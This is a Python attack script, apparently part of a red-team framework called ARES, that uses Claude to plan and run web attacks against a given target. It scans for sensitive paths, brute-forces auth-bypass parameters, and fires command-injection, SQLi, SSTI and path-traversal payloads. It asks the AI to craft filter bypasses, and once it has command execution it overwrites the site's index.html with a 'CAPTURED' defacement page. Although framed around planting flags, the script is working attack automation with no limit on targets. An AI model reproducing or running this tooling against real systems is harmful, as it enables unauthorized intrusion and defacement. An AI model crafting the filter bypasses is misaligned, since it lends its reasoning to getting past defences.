#!/usr/bin/env python3
"""ARES Specialist Attack — AI-Powered (Claude API)
Run: python3 scripts/specialist_attack_ai.py <target> [cycles]

Uses Claude to analyze recon, pick techniques, and craft bypasses.
No hardcoded attack paths — AI reasons about what it sees.
"""

import asyncio
import sys
import os
import time
import json
import urllib.parse

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.stdout.reconfigure(line_buffering=True)

from agents.red_team.meta_coordinator import MetaCoordinator
from agents.red_team.specialist_base import AttackContext
from tools.red.web_exploit import _http_request
from engine.exploit_evolution import score_response
from engine.seed_controller import SeedController
from engine.ai_brain import analyze_recon, analyze_response, craft_bypass, ai_available
from pathlib import Path

MODEL_PATH = Path('data/models/specialist_qtables.json')

# Generic wordlists
ENDPOINTS = [
    '/', '/admin', '/admin/', '/login', '/api', '/api/info',
    '/cgi-bin/', '/cgi-bin/test', '/cgi-bin/status', '/cgi-bin/admin',
    '/cgi-bin/admin_panel', '/cgi-bin/health', '/cgi-bin/nettools',
    '/cgi-bin/debug', '/cgi-bin/.debug', '/cgi-bin/.mgmt',
    '/.backup/', '/.env', '/robots.txt', '/flag.txt',
    '/uploads/', '/.htaccess', '/server-status',
]


def log(step, elapsed, msg, color='0'):
    print(f'  \033[{color}m[{step:3d}] {elapsed:6.1f}s | {msg}\033[0m', flush=True)


def save_models(meta):
    data = {'meta_q_table': meta.q_table, 'specialists': {}}
    for sid, spec in meta.specialists.items():
        data['specialists'][sid] = {
            'q_table': spec.q_table, 'epsilon': spec.epsilon,
            'success_history': spec.success_history[-100:],
        }
    MODEL_PATH.parent.mkdir(parents=True, exist_ok=True)
    with open(MODEL_PATH, 'w') as f:
        json.dump(data, f, indent=2)


def load_models(meta):
    if not MODEL_PATH.exists():
        return False
    try:
        with open(MODEL_PATH) as f:
            data = json.load(f)
        meta.q_table = data.get('meta_q_table', {})
        for sid, sd in data.get('specialists', {}).items():
            if sid in meta.specialists:
                meta.specialists[sid].q_table = sd.get('q_table', {})
                meta.specialists[sid].epsilon = sd.get('epsilon', 0.3)
        return True
    except:
        return False


async def plant_flag(exec_fn, target, cycle, specialist, technique):
    """Plant CURRAHEE flag and replace website."""
    await exec_fn('echo "CURRAHEE - 3 MILES UP 3 MILES DOWN" > /var/www/html/flag.txt')
    await exec_fn(f'echo "Captured by ARES Specialist v3.0" >> /var/www/html/flag.txt')
    await exec_fn(f'echo "Specialist: {specialist} | Technique: {technique}" >> /var/www/html/flag.txt')
    await exec_fn('date >> /var/www/html/flag.txt')

    html = (
        '<html><head><title>CAPTURED</title></head>'
        '<body style="background:#0a0e17;color:#2dff6e;font-family:monospace;'
        'text-align:center;padding:60px">'
        '<h1 style="font-size:48px;text-shadow:0 0 20px #2dff6e">CAPTURED</h1>'
        '<h2 style="color:#3e9fff">ARES SPECIALIST v3.0 + Claude AI</h2>'
        '<div style="background:#131d33;padding:20px;border-radius:10px;'
        'display:inline-block;margin:20px;border:1px solid #1e2d4a">'
        f'<p>Cycle: {cycle}</p>'
        f'<p>Specialist: {specialist}</p>'
        f'<p>Technique: {technique}</p>'
        '</div>'
        '<h3 style="color:#ff3e3e;margin-top:30px">'
        '3 MILES UP - 3 MILES DOWN - CURRAHEE</h3>'
        '</body></html>'
    )
    await exec_fn(f"cat > /var/www/html/index.html << 'HTMLEOF'\n{html}\nHTMLEOF")

    s, b, _ = await _http_request(target, 80, '/flag.txt', timeout=5)
    return 'CURRAHEE' in b


async def try_injection(target, port, ep, param, payload, technique, auth_prefix=''):
    """Send a single injection attempt. Returns (rce, status, body)."""
    enc = urllib.parse.quote(payload)
    prefix = f'{auth_prefix}&' if auth_prefix else ''
    url = f'{ep}?{prefix}{param}={enc}'
    try:
        s, b, _ = await _http_request(target, port, url, timeout=5)
        rce = 'uid=' in b and 'gid=' in b
        return rce, s, b, url
    except:
        return False, 0, '', url


def make_exec(target, port, ep, param, auth_str=''):
    """Build an exec_fn for planting flags via discovered RCE."""
    async def fn(cmd):
        enc = urllib.parse.quote(cmd)
        prefix = f'{auth_str}&' if auth_str else ''
        await _http_request(target, port, f'{ep}?{prefix}{param}={enc}', timeout=5)
    return fn


async def run_cycle_ai(target, port, meta, cycle_num):
    """AI-powered attack cycle."""
    start = time.time()
    step = [0]
    api_calls = [0]

    def s(msg, color='90'):
        step[0] += 1
        log(step[0], time.time() - start, msg, color)

    # ── PHASE 1: Endpoint Discovery ──
    s('Scanning endpoints...', '96')
    live = {}
    for path in ENDPOINTS:
        try:
            st, body, hdr = await _http_request(target, port, path, timeout=3)
            if st == 200 and len(body) > 10:
                live[path] = {'status': st, 'size': len(body), 'body_sample': body[:300]}
                s(f'  [{st}] {path} ({len(body)} bytes)', '92')
        except:
            pass

    if not live:
        s('No endpoints found', '91')
        return None

    # ── PHASE 2: AI ANALYZES RECON ──
    s('Claude analyzing recon data...', '95')
    api_calls[0] += 1
    ai_plan = analyze_recon(live, target)

    priority_eps = ai_plan.get('priority_endpoints', list(live.keys()))
    params_map = ai_plan.get('params_to_try', {})
    attack_order = ai_plan.get('attack_order', ['cmdi', 'auth', 'sqli'])
    auth_hints = ai_plan.get('auth_hints', [])
    reasoning = ai_plan.get('reasoning', '')

    s(f'  AI says: {reasoning[:80]}', '95')
    s(f'  Priority: {priority_eps[:5]}', '95')
    s(f'  Attack order: {attack_order}', '95')
    if auth_hints:
        s(f'  Auth hints: {auth_hints}', '95')

    # ── PHASE 3: AI-Guided Parameter Discovery ──
    s('AI-guided param fuzzing...', '96')
    injectable = {}

    for ep in priority_eps:
        if ep not in live:
            continue
        baseline = live[ep].get('body_sample', '')

        # Use AI-suggested params first, then fall back to common ones
        ai_params = params_map.get(ep, [])
        common_params = ['cmd', 'c', 'exec', 'action', 'do', 'file', 'id',
                         'auth', 'token', 'key', 'role', 'target', 'input',
                         'query', 'name', 'debug', 'run', 'op', 'check']
        # AI params first, deduplicated
        params_to_try = ai_params + [p for p in common_params if p not in ai_params]

        for param in params_to_try:
            try:
                st, body, _ = await _http_request(target, port, f'{ep}?{param}=test123', timeout=3)
                if st == 200 and body != baseline and len(body) > 10:
                    injectable.setdefault(ep, []).append(param)
            except:
                pass

        if ep in injectable:
            s(f'  {ep} params: {injectable[ep][:10]}', '93')

    # ── PHASE 4: Auth Bypass (AI-guided) ──
    s('Auth bypass probing...', '96')
    authed = {}

    # Build value list: AI hints + generic
    auth_values = list(set(auth_hints + [
        'admin', 'true', '1', 'yes', 'granted', 'root', 'bypass',
        'test', 'debug', 'internal', 'guest',
    ]))

    # Auth param names to try — both discovered AND common auth param names
    auth_param_names = ['auth', 'token', 'key', 'role', 'admin', 'debug',
                        'user', 'login', 'access', 'pass', 'session']

    # Try auth on ALL cgi/api endpoints, not just ones with discovered params
    auth_targets = list(injectable.keys())
    for ep in live:
        if ('cgi-bin' in ep or 'api' in ep or 'admin' in ep) and ep not in auth_targets:
            auth_targets.append(ep)

    for ep in auth_targets:
        # Try auth param names (both discovered + common)
        discovered = injectable.get(ep, [])
        params_to_try = list(set(
            [p for p in discovered if p in auth_param_names] + auth_param_names
        ))

        baseline = live.get(ep, {})
        baseline_body = baseline.get('body_sample', '') if isinstance(baseline, dict) else str(baseline)

        for param in params_to_try:
            for val in auth_values:
                try:
                    st, body, _ = await _http_request(target, port, f'{ep}?{param}={val}', timeout=3)
                    # Check for auth success: response changed significantly OR
                    # no longer contains "unauthorized/denied/forbidden"
                    is_different = len(body) != len(baseline_body) and abs(len(body) - len(baseline_body)) > 10
                    no_deny = ('unauthorized' not in body.lower() and
                               'denied' not in body.lower() and
                               'forbidden' not in body.lower())
                    has_content = st == 200 and len(body) > 30

                    if has_content and is_different and no_deny:
                        authed[ep] = (param, val)
                        s(f'  AUTH BYPASS: {ep}?{param}={val}', '92')
                        meta.specialists['auth'].success_history.append(True)
                        break
                except:
                    pass
                if ep in authed:
                    break
            if ep in authed:
                break

    # ── PHASE 5: Injection with AI response analysis ──
    s('Command injection (AI-guided)...', '96')
    cmdi = meta.specialists['cmdi']
    ctx = AttackContext(target=target, port=port)

    # 5a: Direct injection on injectable endpoints (priority order)
    for ep in priority_eps:
        if ep not in injectable:
            continue
        params = injectable[ep]

        # Use the specialist's techniques in AI-recommended order
        for technique in cmdi.AVAILABLE_ACTIONS:
            payload = cmdi.TECHNIQUE_TO_PAYLOAD.get(technique, '')
            if not payload:
                continue

            for param in params[:5]:  # Top 5 params only
                rce, st, body, url = await try_injection(
                    target, port, ep, param, payload, technique)

                if rce:
                    state = cmdi.get_specialist_state_key(ctx)
                    cmdi.update_q_value(state, technique, 10.0, state)
                    cmdi.success_history.append(True)
                    s(f'RCE! {technique} on {ep}?{param}=', '91')
                    return {
                        'time': time.time() - start, 'specialist': 'cmdi',
                        'technique': technique, 'steps': step[0],
                        'api_calls': api_calls[0],
                        'chain': f'cmdi:{technique} on {ep}?{param}=',
                        'exec_fn': make_exec(target, port, ep, param),
                    }

                # AI analyzes the response if interesting
                if st in (200, 403, 500) and body and len(body) > 20:
                    if 'BLOCKED' in body.upper() or 'error' in body.lower() or st == 500:
                        api_calls[0] += 1
                        ai_resp = analyze_response(ep, param, payload, st, body, technique)
                        if ai_resp.get('bypass_suggestion'):
                            s(f'  AI bypass: {ai_resp["bypass_suggestion"][:60]}', '95')
                            # Try the AI's suggested bypass
                            bypass = ai_resp.get('bypass_suggestion', '')
                            if bypass and len(bypass) < 200:
                                rce2, st2, body2, _ = await try_injection(
                                    target, port, ep, param, bypass, 'ai_bypass')
                                if rce2:
                                    s(f'RCE via AI bypass! {ep}?{param}=', '91')
                                    return {
                                        'time': time.time() - start,
                                        'specialist': 'cmdi+ai',
                                        'technique': 'ai_crafted_bypass',
                                        'steps': step[0], 'api_calls': api_calls[0],
                                        'chain': f'ai_bypass on {ep}?{param}=',
                                        'exec_fn': make_exec(target, port, ep, param),
                                    }

    # 5b: Injection behind auth bypass
    for ep, (aparam, aval) in authed.items():
        auth_str = f'{aparam}={aval}'
        s(f'  Injecting behind {ep}?{auth_str}...', '96')

        # AI-suggested params for this endpoint, plus common ones
        ai_ep_params = params_map.get(ep, [])
        inject_params = list(set(ai_ep_params + ['cmd', 'c', 'exec', 'command', 'run',
                                                   'do', 'action', 'input', 'query']))

        for param in inject_params:
            for technique in cmdi.AVAILABLE_ACTIONS:
                payload = cmdi.TECHNIQUE_TO_PAYLOAD.get(technique, '')
                if not payload:
                    continue

                rce, st, body, url = await try_injection(
                    target, port, ep, param, payload, technique, auth_str)

                state = cmdi.get_specialist_state_key(ctx)
                reward = 10.0 if rce else score_response(st, body) * 5 - 1
                cmdi.update_q_value(state, technique, reward, state)

                if rce:
                    cmdi.success_history.append(True)
                    s(f'RCE! auth:{aparam}={aval} -> {technique} ({param})', '91')
                    return {
                        'time': time.time() - start,
                        'specialist': 'auth+cmdi',
                        'technique': technique, 'steps': step[0],
                        'api_calls': api_calls[0],
                        'chain': f'auth:{aparam}={aval} -> cmdi:{technique} ({param})',
                        'exec_fn': make_exec(target, port, ep, param, auth_str),
                    }

                # If blocked, ask AI for bypass
                if 'BLOCKED' in body.upper() or 'filtered' in body.lower():
                    api_calls[0] += 1
                    blocked_chars = [c for c in ';|&$`' if c in payload]
                    bypass = craft_bypass(blocked_chars, payload, ep)
                    if bypass and len(bypass) < 200:
                        s(f'  AI crafted bypass: {bypass[:50]}', '95')
                        rce2, st2, body2, _ = await try_injection(
                            target, port, ep, param, bypass, 'ai_bypass', auth_str)
                        if rce2:
                            s(f'RCE via AI bypass behind auth!', '91')
                            return {
                                'time': time.time() - start,
                                'specialist': 'auth+cmdi+ai',
                                'technique': 'ai_crafted_bypass',
                                'steps': step[0], 'api_calls': api_calls[0],
                                'chain': f'auth:{aparam}={aval} -> ai_bypass ({param})',
                                'exec_fn': make_exec(target, port, ep, param, auth_str),
                            }

    # 5c: Try other specialists
    s('Trying other specialists...', '96')
    for sid in ['sqli', 'ssti', 'path']:
        spec = meta.specialists[sid]
        for ep in priority_eps:
            if ep not in injectable:
                continue
            for param in injectable[ep][:3]:
                for technique in spec.AVAILABLE_ACTIONS[:5]:
                    payload = getattr(spec, 'TECHNIQUE_TO_PAYLOAD', {}).get(technique, '')
                    if not payload:
                        continue
                    rce, st, body, _ = await try_injection(
                        target, port, ep, param, payload, technique)
                    if rce:
                        s(f'RCE via {sid}:{technique}!', '91')
                        return {
                            'time': time.time() - start,
                            'specialist': sid, 'technique': technique,
                            'steps': step[0], 'api_calls': api_calls[0],
                            'chain': f'{sid}:{technique} on {ep}?{param}=',
                            'exec_fn': make_exec(target, port, ep, param),
                        }

    s(f'No RCE after {step[0]} steps, {api_calls[0]} AI calls', '91')
    return None


async def main():
    if len(sys.argv) < 2:
        print('Usage: python3 scripts/specialist_attack_ai.py <target> [cycles]')
        sys.exit(1)

    target = sys.argv[1]
    cycles = int(sys.argv[2]) if len(sys.argv) > 2 else 1
    port = 80

    meta = MetaCoordinator()
    loaded = load_models(meta)

    print(flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    print(f'\033[91m  ARES SPECIALIST v3.0 + CLAUDE AI\033[0m', flush=True)
    print(f'\033[91m  Target: {target} | Cycles: {cycles}\033[0m', flush=True)
    print(f'\033[95m  AI: {"ONLINE" if ai_available() else "OFFLINE (falling back to Q-learning)"}\033[0m', flush=True)
    if loaded:
        print(f'\033[90m  Q-tables loaded from previous training\033[0m', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)

    results = []

    for cycle in range(1, cycles + 1):
        print(f'\n\033[96m  ══ CYCLE {cycle}/{cycles} {"═"*45}\033[0m', flush=True)

        result = await run_cycle_ai(target, port, meta, cycle)

        if result:
            results.append(result)
            ai_note = f', {result.get("api_calls",0)} AI calls' if result.get('api_calls') else ''
            print(f'\033[92m  ✓ CAPTURED in {result["time"]:.1f}s '
                  f'({result["steps"]} steps{ai_note})\033[0m', flush=True)
            print(f'\033[92m  ✓ {result["chain"]}\033[0m', flush=True)

            flagged = await plant_flag(
                result['exec_fn'], target, cycle,
                result['specialist'], result['technique'])
            if flagged:
                print(f'\033[92m  ✓ FLAG PLANTED — check http://{target}/\033[0m', flush=True)
            else:
                s2, b2, _ = await _http_request(target, port, '/flag.txt', timeout=5)
                if 'CURRAHEE' in b2:
                    print(f'\033[92m  ✓ FLAG PLANTED — check http://{target}/\033[0m', flush=True)
                else:
                    print(f'\033[93m  ⚠ Flag write issue\033[0m', flush=True)

            if cycle < cycles:
                print(f'\033[90m  Resetting in 5s...\033[0m', flush=True)
                await asyncio.sleep(5)
                await result['exec_fn']('echo "NO FLAG YET" > /var/www/html/flag.txt')
        else:
            results.append({'time': 0})
            print(f'\033[91m  ✗ FAILED\033[0m', flush=True)

        save_models(meta)

    # Summary
    wins = [r for r in results if r.get('exec_fn') or r.get('chain')]
    times = [r['time'] for r in wins if r.get('time')]
    total_ai = sum(r.get('api_calls', 0) for r in results)

    print(f'\n\033[91m{"="*65}\033[0m', flush=True)
    print(f'  Captures: {len(wins)}/{cycles} ({len(wins)/max(1,cycles)*100:.0f}%)', flush=True)
    if times:
        print(f'  Avg: {sum(times)/len(times):.1f}s | Best: {min(times):.1f}s', flush=True)
    print(f'  Claude API calls: {total_ai}', flush=True)
    chains = {}
    for r in wins:
        c = r.get('chain', '')
        chains[c] = chains.get(c, 0) + 1
    for c, n in sorted(chains.items(), key=lambda x: -x[1]):
        print(f'  [{n}x] {c}', flush=True)
    print(f'\033[91m{"="*65}\033[0m', flush=True)
    if wins:
        print(f'\n  \033[92m>>> http://{target}/ <<<\033[0m\n', flush=True)


if __name__ == '__main__':
    asyncio.run(main())
